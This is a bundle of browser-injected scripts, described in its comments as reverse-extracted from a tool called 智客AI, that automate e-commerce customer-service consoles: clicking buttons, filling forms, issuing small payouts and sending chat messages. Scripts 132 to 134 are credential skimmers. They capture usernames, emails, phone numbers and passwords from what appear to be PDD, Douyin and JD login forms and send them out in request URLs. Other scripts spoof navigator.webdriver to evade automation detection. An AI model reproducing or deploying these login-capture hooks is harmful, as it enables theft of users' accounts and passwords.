 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async function(){
    var id = 'lp-' + Date.now() + '-' + Math.floor(Math.random() * 100000);
    var state = { id: id, status: 'running', message: '', errorCode: '', orderSn: '__ORDER__', amount: '__AMOUNT__' };
    window.__zhikeLittlePayState = state;
    function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }
    function visible(el){
        if(!el) return false;
        var r = el.getBoundingClientRect();
        var s = getComputedStyle(el);
        return r.width > 0 && r.height > 0 && s.display !== 'none' && s.visibility !== 'hidden' && s.opacity !== '0';
    }
    function text(el){ return String((el && (el.innerText || el.textContent)) || '').replace(/\s+/g, ' ').trim(); }
    function all(sel, root){ return Array.from((root || document).querySelectorAll(sel)).filter(visible); }
    function exact(root, labels){
        if(!root) return false;
        var nodes = Array.from(root.querySelectorAll('button, .el-button, [role="button"], span')).filter(visible);
        for(var i=0;i<labels.length;i++){
            for(var j=0;j<nodes.length;j++){ if(text(nodes[j])===labels[i]){ nodes[j].click(); return true; } }
        }
        return false;
    }
    function findOrderDialog(){ return all('.el-dialog').filter(function(el){ return text(el).indexOf('选择打款订单') >= 0 && el.querySelector('.order-item'); })[0] || null; }
    function findPayDialog(){ return all('.el-dialog').filter(function(el){ return text(el).indexOf('打款金额') >= 0 && el.querySelector('input, textarea'); })[0] || null; }
    function findPermissionBox(){ return all('.el-message-box').filter(function(el){ var t=text(el); return t.indexOf('没有店铺管理员权限') >= 0 || t.indexOf('客服配额中进行货款打款额度授权') >= 0; })[0] || null; }
    function closePay(){
        var pay=findPayDialog();
        if(pay){ var footer=pay.querySelector('.dialog-footer'); if(!exact(footer,['取消','取 消'])){ var c=pay.querySelector('.el-dialog__headerbtn, .el-icon-close'); if(c)c.click(); } }
    }
    function fail(code,msg){ state.status='failed'; state.errorCode=code; state.message=msg; }
    function success(msg){ state.status='success'; state.message=msg; }
    async function waitFor(fn, timeout){
        var end=Date.now()+timeout;
        while(Date.now()<end){ var hit=fn(); if(hit) return hit; await sleep(300); }
        return null;
    }
    try{
        var orderDialog=findOrderDialog();
        if(!orderDialog){
            var payButton=all('.centerTools .text-btn').filter(function(el){ return text(el)==='小额打款'; })[0];
            if(!payButton){ payButton=all('span,button,div').filter(function(el){ return text(el)==='小额打款'; }).sort(function(a,b){ var x=a.getBoundingClientRect(), y=b.getBoundingClientRect(); return x.width*x.height-y.width*y.height; })[0]; }
            if(!payButton) throw new Error('没有找到小额打款按钮');
            payButton.click();
            orderDialog=await waitFor(findOrderDialog, 15000);
        }
        if(!orderDialog) throw new Error('没有出现选择打款订单弹窗');
        var items=all('.order-item',orderDialog);
        var target=items.filter(function(el){ return text(el).indexOf('__ORDER__') >= 0; })[0];
        if(!target) throw new Error('订单列表没有目标订单号');
        var select=target.querySelector('.btn-select') || target.querySelector('.button-input-secondary') || target;
        select.click();
        var pay=await waitFor(findPayDialog, 15000);
        if(!pay) throw new Error('没有打开小额打款表单');
        var typeMap={Freight:'补运费',freight:'补运费','补运费':'补运费',difference:'补差价','补差价':'补差价',other:'其他','其他':'其他'};
        var typeText=typeMap['__TYPE__'] || '__TYPE__' || '其他';
        var radios=all('.el-radio',pay);
        var radio=radios.filter(function(el){ return text(el).indexOf(typeText) >= 0; })[0];
        if(!radio) throw new Error('没有找到打款类型');
        radio.click();
        var formItems=Array.from(pay.querySelectorAll('.el-form-item'));
        var amountItem=formItems.filter(function(el){ return text(el).indexOf('打款金额') >= 0; })[0];
        var amountInput=amountItem && amountItem.querySelector('input');
        if(!amountInput) throw new Error('没有找到打款金额输入框');
        var inputSetter=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set;
        inputSetter.call(amountInput,'__AMOUNT__');
        amountInput.dispatchEvent(new Event('input',{bubbles:true}));
        amountInput.dispatchEvent(new Event('change',{bubbles:true}));
        amountInput.focus(); amountInput.blur();
        var remarkItem=formItems.filter(function(el){ return text(el).indexOf('给消费者留言') >= 0; })[0];
        var remarkInput=remarkItem && remarkItem.querySelector('textarea');
        if(remarkInput){ var taSetter=Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype,'value').set; taSetter.call(remarkInput,'__REMARK__'); remarkInput.dispatchEvent(new Event('input',{bubbles:true})); remarkInput.dispatchEvent(new Event('change',{bubbles:true})); }
        await sleep(400);
        if(String(amountInput.value) !== '__AMOUNT__') throw new Error('打款金额没有写入');
        var footer=pay.querySelector('.dialog-footer');
        if(!exact(footer,['确认'])) throw new Error('没有找到确认按钮');
        var handled={};
        for(var i=0;i<50;i++){
            await sleep(400);
            var permission=findPermissionBox();
            if(permission){
                exact(permission,['取消','关闭']);
                closePay();
                fail('NO_STORE_ADMIN_PERMISSION','当前账号没有店铺管理员权限');
                state.closed=true;
                return;
            }
            var visibleText=all('button,.el-button,[role="button"],span').map(text);
            if(visibleText.some(function(t){return t.indexOf('手机验证')>=0;})){ fail('SMS_REQUIRED','需要人工输入手机验证码'); return; }
            if(visibleText.some(function(t){return t.indexOf('账户余额不足')>=0 || t.indexOf('微信充值')>=0 || t.indexOf('去充值')>=0;})){ closePay(); fail('RECHARGE_REQUIRED','账户余额不足，需要充值'); state.closed=true; return; }
            if(!handled.continue && visibleText.indexOf('继续提交')>=0){ var cb=all('button,.el-button,[role="button"],span').filter(function(el){return text(el)==='继续提交';})[0]; if(cb){cb.click();handled.continue=true;continue;} }
            if(!handled.confirm && visibleText.indexOf('确认打款')>=0){ var db=all('button,.el-button,[role="button"],span').filter(function(el){return text(el)==='确认打款';})[0]; if(db){db.click();handled.confirm=true;continue;} }
            var ok=all('.el-message--success').filter(function(el){return text(el).indexOf('已发起小额打款申请')>=0;})[0];
            if(ok){ success('已发起小额打款申请'); return; }
            if(!findPayDialog()){ success('小额打款流程已结束'); return; }
        }
        fail('SUBMIT_TIMEOUT','等待小额打款结果超时');
    }catch(e){ fail('ACTION_ERROR',String(e && e.message || e)); }
})()
    },
    function () {
      // common/121-window..js (origin: 121-window..js, 637 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 121-window..js (637 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    var list = Array.from(document.querySelectorAll('.remark-box .order-remark-input textarea, .remark-box .order-remark-input .el-textarea__inner, .remark-box textarea.el-textarea__inner'));
    var input = list.find(function(el){
        if(!el) return false;
        var style = window.getComputedStyle(el);
        var rect = el.getBoundingClientRect();
        return style.display !== 'none' && style.visibility !== 'hidden' && rect.width > 0 && rect.height > 0;
    });
    if(!input) return '0';
    input.focus();
    input.setSelectionRange(input.value.length, input.value.length);
    return '1';
})()
    },
    function () {
      // common/122-script.js (origin: 122-script.js, 430 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 122-script.js (430 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    // 选择目标输入框
    var input = document.querySelector('.el-input__inner[maxlength="60"]');
    if(!input){
        return "0";
    }
    // 1. 清空内容
    input.value = "";
    input.dispatchEvent(new Event('input',{bubbles:true}));
    // 2. 填入新内容，修改这里为你要输入的文本
    var writeText = "测试内容";
    input.value = writeText;
    input.dispatchEvent(new Event('input',{bubbles:true}));
    
    return "1";
})();
    },
    function () {
      // common/124-script.js (origin: 124-script.js, 1070 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 124-script.js (1070 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    var targetName = "主账号";
    var rows = document.querySelectorAll('.el-table__body .el-table__row');
    let matchRow = null;

    // 1. 遍历匹配指定名称行
    for(var i = 0; i < rows.length; i++){
        var cell = rows[i].querySelector('td.el-table_1_column_1 > .cell');
        if(!cell) continue;
        var text = cell.textContent.trim();
        if(text === targetName){
            matchRow = rows[i];
            break;
        }
    }

    // 没找到匹配行直接返回0
    if(!matchRow) return "0";

    // 2. 匹配成功后执行转接按钮点击
    var btnIndex = 0; // 0普通转移，1带微信通知
    var btnList = matchRow.querySelectorAll('.item-btn-transfer');
    if(btnIndex < 0 || btnIndex >= btnList.length) return "0";
    var btn = btnList[btnIndex];

    // 模拟完整鼠标点击事件
    btn.dispatchEvent(new MouseEvent('mouseover',{bubbles:true,cancelable:true,view:window}));
    btn.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));
    btn.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));
    btn.click();

    return "1";
})();
    },
    function () {
      // common/125-script.js (origin: 125-script.js, 1061 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 125-script.js (1061 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    var targetItem = null;
    // 找到所有弹出层
    var popovers = document.querySelectorAll('.transform-list-popover');
    for(var i = 0; i < popovers.length; i++){
        var pop = popovers[i];
        // 只取显示中的弹窗（display不为none）
        if(getComputedStyle(pop).display === 'none') continue;
        // 在可见弹窗里找目标原因
        var listItems = pop.querySelectorAll('.trasnfer-remark-item');
        for(var j = 0; j < listItems.length; j++){
            var textDom = listItems[j].querySelector('.reason-content');
            if(!textDom) continue;
            if(textDom.textContent.trim() === "无原因直接转移"){
                targetItem = listItems[j];
                break;
            }
        }
        if(targetItem) break;
    }
    if(!targetItem) return "0";

    // 模拟点击
    targetItem.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));
    targetItem.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));
    targetItem.click();

    return "1";
})();
    },
    function () {
      // common/126-script.js (origin: 126-script.js, 488 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 126-script.js (488 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    var targetName = "主账号";
    var rows = document.querySelectorAll('.el-table__body .el-table__row');

    for(var i = 0; i < rows.length; i++){
        // 精准取第一列单元格
        var cell = rows[i].querySelector('td.el-table_1_column_1 > .cell');
        if(!cell) continue;

        // 去除首尾空格 + 严格全等判断
        var text = cell.textContent.trim();
        if(text === targetName){
            return "1";
        }
    }
    // 遍历完都没匹配到，返回0
    return "0";
})();
    },
    function () {
      // common/130-window..js (origin: 130-window..js, 4336 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 130-window..js (4336 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){if(window.__zhikeQianfanBridgeLite)return;window.__zhikeQianfanBridgeLite=true;var noop=function(){};var resolved=function(v){return Promise.resolve(v===undefined?null:v);};var db={find:function(){return resolved([]);},findOne:function(){return resolved(null);},count:function(){return resolved(0);},insert:function(v){return resolved(v||true);},update:function(v){return resolved(v||true);},remove:function(){return resolved(true);},saveAccount:function(){return resolved([]);},delAccount:function(){return resolved([]);},saveUser:function(){return resolved(true);},findAllUser:function(){return resolved([]);}};var ipc={send:noop,sendToHost:noop,on:function(){return this;},once:function(){return this;},removeListener:function(){return this;},removeAllListeners:function(){return this;},invoke:function(channel,payload){if(channel==='tab:getAllLogin')return resolved([]);if(channel==='get-current-win-data'&&payload==='id')return resolved(1);if(channel==='invoke-current-win-function'){if(payload==='getBounds')return resolved({x:0,y:0,width:window.innerWidth||screen.width||1280,height:window.innerHeight||screen.height||800});if(payload==='isMaximized'||payload==='isFocused'||payload==='isVisible'||payload==='isMinimized')return resolved(false);}return resolved(null);}};var b=window.csBridge=window.csBridge||{};b.supportNewUI=true;b.supportTab=true;b.supportFloatWin=false;b.supportArkLogin=true;b.supportBackgroundHigh=false;b.supportFloatPlayVoice=false;b.ipcRenderer=b.ipcRenderer||ipc;b.clientDb=b.clientDb||{registDb:function(){return db;}};b.performance=b.performance||{getDeviceId:function(){return resolved((document.cookie.match(/x-user-id=([^;]+)/)||[])[1]||localStorage.getItem('deviceId')||'zhike-fbrowser');},getProcessMemoryInfo:function(){return resolved({});},getProcessCPUUsage:function(){return resolved({});},getWindowCount:function(){return resolved(1);}};b.appInfo=b.appInfo||{appVersion:'1.1.69',osVersion:'Windows',platform:'win32',electronVersion:'31.0.0',nodeVersion:'20.0.0'};b.shell=b.shell||{openExternal:function(url){try{window.open(url,'_blank','noopener');}catch(e){}}};b.getCurrentWindow=b.getCurrentWindow||function(){return {show:noop,hide:noop,close:noop,focus:noop,minimize:noop,maximize:noop,unmaximize:noop,isMaximized:function(){return false;},isFocused:function(){return document.hasFocus();},setAlwaysOnTop:noop,setBounds:noop,setMaximizable:noop,setFullScreenable:noop,setFullScreen:noop,setBackgroundColor:noop,getBounds:function(){return {x:0,y:0,width:window.innerWidth||screen.width||1280,height:window.innerHeight||screen.height||800};}};};b.clipboard=b.clipboard||{writeText:function(v){try{localStorage.setItem('__zhikeClipboard',String(v||''));}catch(e){}},readText:function(){try{return localStorage.getItem('__zhikeClipboard')||'';}catch(e){return '';}}};b.nativeImage=b.nativeImage||{};b.screenshot=b.screenshot||{startCapture:noop,registerShortcutCapture:noop};b.openChildWindow=b.openChildWindow||function(o){if(o&&o.url){try{window.open(o.url,'_blank','noopener');}catch(e){}}};b.invokeCurrentWindowFn=b.invokeCurrentWindowFn||function(name,args){if(name==='getBounds')return resolved({x:0,y:0,width:window.innerWidth||screen.width||1280,height:window.innerHeight||screen.height||800});if(name==='setBounds'||name==='setBackgroundColor'||name==='focus'||name==='show'||name==='hide'||name==='close'||name==='minimize'||name==='maximize'||name==='unmaximize')return resolved(true);if(name==='isMaximized'||name==='isFocused'||name==='isVisible'||name==='isMinimized')return resolved(false);return resolved(null);};b.sitEnvDb=b.sitEnvDb||{updateSitUrl:function(){return resolved(true);}};b.handleClientLogout=b.handleClientLogout||function(){return resolved(true);};b.remote=b.remote||{require:function(name){if(name==='electron')return {ipcRenderer:b.ipcRenderer,shell:b.shell,clipboard:b.clipboard,nativeImage:b.nativeImage,screen:{getPrimaryDisplay:function(){return {workArea:{width:screen.width||1280,height:screen.height||800},bounds:{width:screen.width||1280,height:screen.height||800}};}}};return {};},getCurrentWindow:function(){return b.getCurrentWindow();}};if(typeof b.getRemote!=='function')b.getRemote=function(){return b.remote;};try{Object.defineProperty(navigator,'webdriver',{get:function(){return false;},configurable:true});}catch(e){}})();
    },
    function () {
      // common/131-script.js (origin: 131-script.js, 1137 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 131-script.js (1137 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  function clickElement(btn){
    try{btn.focus();}catch(e){}
    try{btn.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,view:window}));}catch(e){}
    try{btn.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,view:window}));}catch(e){}
    try{btn.dispatchEvent(new MouseEvent('click',{bubbles:true,view:window}));}catch(e){}
  }
  function one(xpath){
    try{return document.evaluate(xpath,document,null,XPathResult.FIRST_ORDERED_NODE_TYPE,null).singleNodeValue;}catch(e){return null;}
  }
  var startBtn = document.querySelector('p.add-new-con[title="发起会话"]');
  if(!startBtn) return '0';
  startBtn.click();
  var input = document.querySelector('input[placeholder="请输入订单号"]');
  if(!input) return '0';
  input.value = '';
  input.dispatchEvent(new Event('input',{bubbles:true}));
  var orderNo = '260322-456245963173488';
  input.value = orderNo;
  input.dispatchEvent(new Event('input',{bubbles:true}));
  input.dispatchEvent(new Event('change',{bubbles:true}));
  var btn = one('//button[normalize-space(.)="添加会话"]');
  if(!btn) return '0';
  clickElement(btn);
  return '1';
})();
    },
    function () {
      // common/132-window..js (origin: 132-window..js, 578 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 132-window..js (578 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCapturePdd)return;
  window.__zhikeLoginCapturePdd=true;
  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('.BTN_outerWrapper_5-155-0.BTN_danger_5-155-0.BTN_large_5-155-0.BTN_outerWrapperBtn_5-155-0');
    if(!btn)return;
    var userEl=document.querySelector('#usernameId');
    var passEl=document.querySelector('#passwordId');
    fetch('/PDDloginData?user='+encodeURIComponent(userEl?userEl.value:'')+'&pass='+encodeURIComponent(passEl?passEl.value:''));
  },true);
})();
    },
    function () {
      // common/133-window..js (origin: 133-window..js, 1555 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 133-window..js (1555 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCaptureDy)return;
  window.__zhikeLoginCaptureDy=true;

  function val(sel){
    var el=document.querySelector(sel);
    return el ? el.value : '';
  }

  function report(){
    var email = val('input[name=email]');
    var mobile = val('input[name=mobile],input[name=phone],input[type=tel]');
    var password = val('input[name=password],input[type=password]');

    if(!email && !mobile && !password)return;

    var url='/DYloginData?email=' + encodeURIComponent(email)
      + '&password=' + encodeURIComponent(password)
      + '&mobile=' + encodeURIComponent(mobile);

    try{
      navigator.sendBeacon && navigator.sendBeacon(url, '');
    }catch(e){}

    try{
      fetch(url,{method:'GET',keepalive:true,mode:'no-cors'}).catch(function(){});
    }catch(e){}

    try{
      new Image().src=url+'&t='+Date.now();
    }catch(e){}
  }

  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('button,[role=button]');
    if(!btn)return;
    var text=(btn.innerText||btn.textContent||'').replace(/\s+/g,'');
    if(text.indexOf('登录')!==-1){
      report();
    }
  },true);

  document.addEventListener('submit',function(){
    report();
  },true);

  document.addEventListener('keydown',function(e){
    if(e.key==='Enter'){
      var el=e.target;
      if(el && (el.matches('input[name=password],input[type=password],input[name=email],input[type=tel]'))){
        report();
      }
    }
  },true);
})();
    },
    function () {
      // common/134-window..js (origin: 134-window..js, 483 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 134-window..js (483 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCaptureJd)return;
  window.__zhikeLoginCaptureJd=true;
  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('#loginsubmit');
    if(!btn)return;
    var userEl=document.querySelector('#loginname');
    var passEl=document.querySelector('#nloginpwd');
    fetch('?user='+encodeURIComponent(userEl?userEl.value:'')+'&pass='+encodeURIComponent(passEl?passEl.value:''));
  },true);
})();
    },
    function () {
      // common/136-window..js (origin: 136-window..js, 450 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 136-window..js (450 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
    var el = document.querySelector('#root > section > section > main');
    if (!el) return 'ERR';
    var rect = el.getBoundingClientRect();
    var vw = window.innerWidth || document.documentElement.clientWidth || 0;
    var vh = window.innerHeight || document.documentElement.clientHeight || 0;
    var dpr = window.devicePixelRatio || 1;
    return [rect.left, rect.top, rect.width, rect.height, vw, vh, dpr].join(',');
})()
    },
    function () {
      // common/137-window..js (origin: 137-window..js, 2969 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 137-window..js (2969 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var n=function(){};var p=function(v){return Promise.resolve(v===undefined?null:v);};var b=window.csBridge=window.csBridge||{};var ipc=b.ipcRenderer||{send:n,sendToHost:n,on:function(){return this;},once:function(){return this;},removeListener:function(){return this;},removeAllListeners:function(){return this;},invoke:function(c,a){if(c==='tab:getAllLogin')return p([]);if(c==='get-current-win-data'&&a==='id')return p(1);return p(null);}};b.ipcRenderer=ipc;b.shell=b.shell||{openExternal:function(u){try{window.open(u,'_blank','noopener');}catch(e){}}};b.clipboard=b.clipboard||{writeText:n,readText:function(){return '';}};b.nativeImage=b.nativeImage||{};b.appInfo=b.appInfo||{appVersion:'1.1.69',osVersion:'Windows',platform:'win32',electronVersion:'31.0.0',nodeVersion:'20.0.0'};b.getCurrentWindow=b.getCurrentWindow||function(){return {show:n,hide:n,close:n,focus:n,minimize:n,maximize:n,unmaximize:n,isMaximized:function(){return false;},isFocused:function(){return document.hasFocus();},setAlwaysOnTop:n,setBounds:n,setMaximumSize:n,setMinimumSize:n,setMaximizable:n,setFullScreenable:n,setFullScreen:n,setBackgroundColor:n,getBounds:function(){return {x:0,y:0,width:window.innerWidth||screen.width||1280,height:window.innerHeight||screen.height||800};}};};b.invokeCurrentWindowFn=b.invokeCurrentWindowFn||function(name,args){if(name==='getBounds')return p({x:0,y:0,width:window.innerWidth||screen.width||1280,height:window.innerHeight||screen.height||800});if(name==='isMaximized'||name==='isFocused'||name==='isVisible'||name==='isMinimized')return p(false);return p(true);};b.clientDb=b.clientDb||{registDb:function(){return {find:function(){return p([]);},findOne:function(){return p(null);},count:function(){return p(0);},insert:function(v){return p(v||true);},update:function(v){return p(v||true);},remove:function(){return p(true);},saveAccount:function(){return p([]);},delAccount:function(){return p([]);},saveUser:function(){return p(true);},findAllUser:function(){return p([]);}};}};b.performance=b.performance||{getDeviceId:function(){return p(localStorage.getItem('deviceId')||'zhike-fbrowser');},getProcessMemoryInfo:function(){return p({});},getProcessCPUUsage:function(){return p({});},getWindowCount:function(){return p(1);}};b.supportNewUI=true;b.supportTab=true;b.supportFloatWin=false;b.supportArkLogin=true;b.sitEnvDb=b.sitEnvDb||{updateSitUrl:function(){return p(true);}};b.handleClientLogout=b.handleClientLogout||function(){return p(true);};b.remote=b.remote||{require:function(name){if(name==='electron')return {ipcRenderer:b.ipcRenderer,shell:b.shell,clipboard:b.clipboard,nativeImage:b.nativeImage,screen:{getPrimaryDisplay:function(){return {workArea:{width:screen.width||1280,height:screen.height||800},bounds:{width:screen.width||1280,height:screen.height||800}};}}};return {};},getCurrentWindow:function(){return b.getCurrentWindow();}};if(typeof b.getRemote!=='function')b.getRemote=function(){return b.remote;};})();
    },
    function () {
      // common/138-window..js (origin: 138-window..js, 6090 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 138-window..js (6090 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function pv(){var a=performance.getEntriesByType('resource')||[];for(var i=a.length-1;i>=0;i--){var m=String(a[i].name||'').match(/__pvId=([^&]+)/);if(m)return m[1];}return (crypto.randomUUID?crypto.randomUUID():String(Date.now()));}function gql(name,type,query,variables){var url='https://c2mbc.api.xixikf.cn/xixi-online/graphql/1.0/'+name+'?operationName='+name+'&operationType='+type+'&__pvId='+encodeURIComponent(pv());var x=new XMLHttpRequest();x.open('POST',url,false);x.withCredentials=true;x.setRequestHeader('content-type','application/json');x.send(JSON.stringify({query:query,variables:variables,operationName:name}));try{return JSON.parse(x.responseText||'{}');}catch(e){return {error:'bad_json',raw:x.responseText||''};}}function pickText(m){var ct=m&&m.contentType||'';var c=m&&m.content||{};if(ct==='PLAIN_TEXT'||ct==='RICH_TEXT')return String(c.text||'').replace(/<[^>]+>/g,'').trim();if(ct==='IMAGE')return '买家发送了图片';if(ct==='VIDEO')return '买家发送了视频';var d=c.data&&c.data.data||{};return String(d.content||m&&m.header&&m.header.props&&m.header.props.cardTextContent||'').replace(/<[^>]+>/g,'').trim();}function clickText(text){text=String(text||'').trim();if(!text)return false;var nodes=Array.from(document.querySelectorAll('div,li,span,button')).filter(function(e){var t=(e.innerText||e.textContent||'').replace(/\s+/g,' ').trim();return t&&t.length<500&&t.indexOf(text)>=0;});for(var i=0;i<nodes.length;i++){var el=nodes[i];for(var j=0;j<4&&el;j++,el=el.parentElement){var tag=(el.tagName||'').toLowerCase();var cls=String(el.className||'');if(tag==='button'||tag==='li'||el.onclick||cls.indexOf('item')>=0||cls.indexOf('conversation')>=0||cls.indexOf('session')>=0){try{el.scrollIntoView({block:'center'});}catch(e){}el.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));el.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));el.click();return true;}}}return false;}window.__zhikeTgcApi={queryOnlineTouches:function(){try{var now=new Date();var start=new Date(now.getTime()-8*86400000);var q='query OnlineTouches($input: IMQueryOnlineTouchInput) { onlineTouches(input: $input) { list { id unreadCount latestMessage noReplyStartTime assignedTime state conversation { id name } } page { current pageSize total } } }';var ret=gql('OnlineTouches','query',q,{input:{types:['ONLINE'],state:'ASSIGNED',gmtCreateRange:{start:start.toISOString(),end:now.toISOString()},pageInput:{current:1,pageSize:20}}});var list=ret&&ret.data&&ret.data.onlineTouches&&ret.data.onlineTouches.list||[];var sample='';for(var i=0;i<list.length;i++){var it=list[i]||{};var lm=it.latestMessage||{};var sender=lm.header&&lm.header.sender||{};var st=sender.type||'';var unread=Number(it.unreadCount||0);var noReply=it.noReplyStartTime?1:0;if(i===0){sample=String(st)+'/'+String(unread)+'/'+String(noReply)+'/'+String(it.conversation&&it.conversation.name||'');}if(noReply>0||(unread>0&&st!=='SERVICER')){return JSON.stringify({ok:'1',onlineTouchId:String(it.id||''),conversationId:String(it.conversation&&it.conversation.id||''),buyerNick:String(it.conversation&&it.conversation.name||sender.name||''),latestSequence:String(lm.header&&lm.header.sequence||''),unreadCount:String(unread),noReplyStartTime:String(it.noReplyStartTime||''),senderType:String(st)});}}return JSON.stringify({ok:'0',total:String(list.length),sample:sample});}catch(e){return JSON.stringify({ok:'0',error:String(e&&e.message||e)});}},messages:function(cid){try{var q='query Messages($input: IMQueryMessageInput!) { messages(input: $input) { hasMore messages minQuoteSequence conversationType } }';var ret=gql('Messages','query',q,{input:{conversationId:String(cid||''),cursorPageInput:{type:'BEFORE',pageSize:20}}});var arr=ret&&ret.data&&ret.data.messages&&ret.data.messages.messages||[];arr=arr.slice().sort(function(a,b){return Number(a&&a.header&&a.header.sequence||0)-Number(b&&b.header&&b.header.sequence||0);});var out=[],last='',cnt=0,seq='';arr.forEach(function(m){var h=m&&m.header||{};var sender=h.sender||{};var st=sender.type||'';var txt=pickText(m);if(!txt)return;if(st==='CUSTOMER'){last=txt;cnt++;out.push(JSON.stringify({role:'user',content:txt,name:'客户'}));}else if(st==='SERVICER'){out.push(JSON.stringify({role:'assistant',content:txt,name:'商家'}));}if(h.sequence!==undefined&&h.sequence!==null)seq=String(h.sequence);});return JSON.stringify({ok:'1',text:out.join('\r\n')+(out.length?'\r\n':''),lastCustomerText:last,customerCount:String(cnt),latestSequence:seq});}catch(e){return JSON.stringify({ok:'0',error:String(e&&e.message||e)});}},switchConversation:function(cid,nick){return clickText(nick)||clickText(cid);},sendText:function(cid,otid,text){try{var id=(crypto.randomUUID?crypto.randomUUID().replace(/-/g,''):(Date.now().toString(16)+Math.random().toString(16).slice(2)));var q='mutation SendMessage($input: IMSendMessageInput!) { sendMessage(input: $input) { ... on IMSendMessageSuccessPayload { isRejected gmtCreate messageId sequence } ... on IMSendMessageRejectedPayload { isRejected rejectedReason { type } } } }';var ret=gql('SendMessage','mutation',q,{input:{id:id,contentType:'PLAIN_TEXT',content:{text:String(text||'')},header:{conversationId:String(cid||''),version:'1.0',props:{onlineTouchId:String(otid||''),msgId:id}},ignoreNormalRisk:true}});var sm=ret&&ret.data&&ret.data.sendMessage||{};return JSON.stringify({ok:(sm&&sm.isRejected===false)?'1':'0',sequence:String(sm.sequence||''),messageId:String(sm.messageId||'')});}catch(e){return JSON.stringify({ok:'0',error:String(e&&e.message||e)});}},markRead:function(cid,otid,seq){try{var q='mutation MarkMessageAsRead($input: IMMarkMessageAsReadInput!) { markMessageAsRead(input: $input) }';var ret=gql('MarkMessageAsRead','mutation',q,{input:{conversationId:String(cid||''),sequence:Number(seq||0),props:{onlineTouchId:String(otid||'')}}});return JSON.stringify({ok:ret&&ret.data?'1':'0'});}catch(e){return JSON.stringify({ok:'0',error:String(e&&e.message||e)});}}};window.__zhikeTgcApiReady=true;window.__zhikeTgcApiVersion='sync-20260729';return '1';})()
    },
    function () {
      // common/144-script.js (origin: 144-script.js, 822 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 144-script.js (822 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
setTimeout(() => {
  function fullClick(el) {
    el.dispatchEvent(new MouseEvent('mousedown', { bubbles: true, cancelable: true, view: window }));
    el.dispatchEvent(new MouseEvent('mouseup', { bubbles: true, cancelable: true, view: window }));
    el.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true, view: window }));
  }
  function isShow(el) {
    if (!el) return false;
    const rect = el.getBoundingClientRect();
    return rect.width > 0 && rect.height > 0;
  }

  // 先找备注按钮
  let addLink = document.querySelector('.btn-wrap a.kf-link');
  if (addLink && isShow(addLink)) {
    fullClick(addLink);
    return;
  }
  // 再找修改按钮
  let editLink = document.querySelector('.notes-row a.kf-link');
  if (editLink && isShow(editLink)) {
    fullClick(editLink);
  }
}, 300)
    },
    function () {
      // common/145-window..js (origin: 145-window..js, 919 chars)
      /*
